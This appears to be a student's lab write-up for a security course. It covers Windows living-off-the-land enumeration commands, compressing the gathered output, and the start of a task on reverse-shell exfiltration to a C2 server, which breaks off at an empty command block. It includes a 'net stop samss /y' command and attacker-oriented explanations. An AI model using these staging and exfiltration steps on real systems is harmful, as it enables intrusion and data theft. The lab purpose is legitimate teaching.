# Contents:

* ### **[Task 1: Enumeration](https://github.com/aljimenez28/SEC-335/wiki/Staging-and-Exfiltration/#task-1-enumeration)**
* ### **[Task 2: Exfiltration via C2 Channel](https://github.com/aljimenez28/SEC-335/wiki/Staging-and-Exfiltration/#task-2-exfiltration-via-c2-channel)**






# Task 1: Enumeration
<img width="550" height="150" alt="image" src="https://github.com/user-attachments/assets/af5b413b-4d7a-4987-ac49-72b49ce5d91d" />




## Enumeration Commands

[Enumeration.ps1!](https://github.com/aljimenez28/SEC-335/blob/main/enumerate.ps1)

My enumeration script that I made in notepad:

<img width="556" height="275" alt="image" src="https://github.com/user-attachments/assets/dcbf336b-b5c6-4361-9c43-081c6c7807c0" />


***

### **LOLbin Command #1:**
```
wmic qfe list brief
```

<img width="928" height="124" alt="image" src="https://github.com/user-attachments/assets/b6a35a6d-fee9-4839-b19d-a35790c2bbab" />


**What it gathers:**

This command gathers the updates installed on the machine, when they were installed, the hotfix, and who they were installed by

**Why an attacker wants it:**

This is essential for an attacker because if a system is out of date or missing an update, it could have vulnerabilities and other possible exploits


### **LOLbin Command #2**
```
cmd /c set
```

<img width="1006" height="560" alt="image" src="https://github.com/user-attachments/assets/27528d2e-8746-403a-a205-193d6ce47fca" />


**Why is this important to an attacker:**

``set`` is used to display the system's variables. ``/c`` makes sure that the window is closed right after it is run and this could be useful for an attacker if they are running a script in the background.


### LOLbin command #3
```
netsh interfact show interface
```

<img width="520" height="82" alt="image" src="https://github.com/user-attachments/assets/43d02aff-b7bb-4a27-8d83-df0af683d3c0" />


**What it gathers:**

Shows the network interfaces on the Windows system and their administrative/connection status


**Why an attacker wants it:**

It can reveal which network interfaces are present and which ones are currently connected, helping an attacker understand the host's network environment.

### LOLbin Command #4: net.exe
```
C:\Windows\system32\net.exe stop "samss" /y
```

<img width="502" height="72" alt="image" src="https://github.com/user-attachments/assets/8d7487a9-ec64-441e-995b-b69abab1e13a" />


**Why is this important to an attacker:**

This command has the ability to stop or pause services on the target system.


### LOLbin Command #5:
```
nslookup firefox.com
```

<img width="250" height="124" alt="image" src="https://github.com/user-attachments/assets/7fd00efd-4cca-4a7c-927f-45ff06b3c643" />


**Why could this be useful for an attacker:**

This is useful because it reveals the DNS server that is being used by the machine.



***


### Compression

After completing all enumeration commands, compress all output files into one archive using each of these compression tools from the “Lab Environment Setup.”

* Switch to WindowsISE, type in [the following script](https://github.com/aljimenez28/SEC-335/blob/main/enum.ddf) and make it into a .dds file. Then type in the ``Compress-Archive`` command to compress it into a zip file

```
Compress-Archive -Path C:\temp\*.txt -DestinationPath C:\temp\archives\enum_out_pscompress.zip
```

<img width="890" height="457" alt="image" src="https://github.com/user-attachments/assets/4d1d5f94-6f83-486c-a37b-d53b73cb0573" />


* Here, 7zip was the method of compression

```
"C:\Program Files\7-zip\7z.exe" a -tzip C:\temp\archives\enum_out_7z.zip C:\temp\*.txt
```

<img width="872" height="252" alt="image" src="https://github.com/user-attachments/assets/ddc3a22e-aedf-4df1-8b94-f2a52502133a" />

* Here I used tar to compress the file into a zip file and then used ``%errorlevel%`` to confirm that the file was made

```
tar -czvf C:\temp\archives\enum_out.tar.gz -C C:\temp *.txt
```

<img width="649" height="76" alt="image" src="https://github.com/user-attachments/assets/e692cae3-c29e-4db1-a594-fec89510d229" />



* Here the file was compressed in a .cab format using this command:

```
makecab /f C:\temp\enum.ddf
```

<img width="448" height="146" alt="image" src="https://github.com/user-attachments/assets/ba197430-3006-4813-a246-6cd243a4db09" />

* The proper result: 

<img width="596" height="160" alt="image" src="https://github.com/user-attachments/assets/af897c4d-cfa7-4573-aba9-54567d71ec68" />









# Task 2: Exfiltration via C2 Channel

Objective: Establish a reverse shell and exfiltrate the compressed archives to your C2 server.

<img width="624" height="135" alt="image" src="https://github.com/user-attachments/assets/041b4fa7-5d5b-440e-ab2e-f1ceb1b72990" />


## Part A: Reverse Shell Setup

1. Generate a Meterpreter payload for your Windows VM and don’t use port 4444.
> In your Kali VM run the following command
```

```
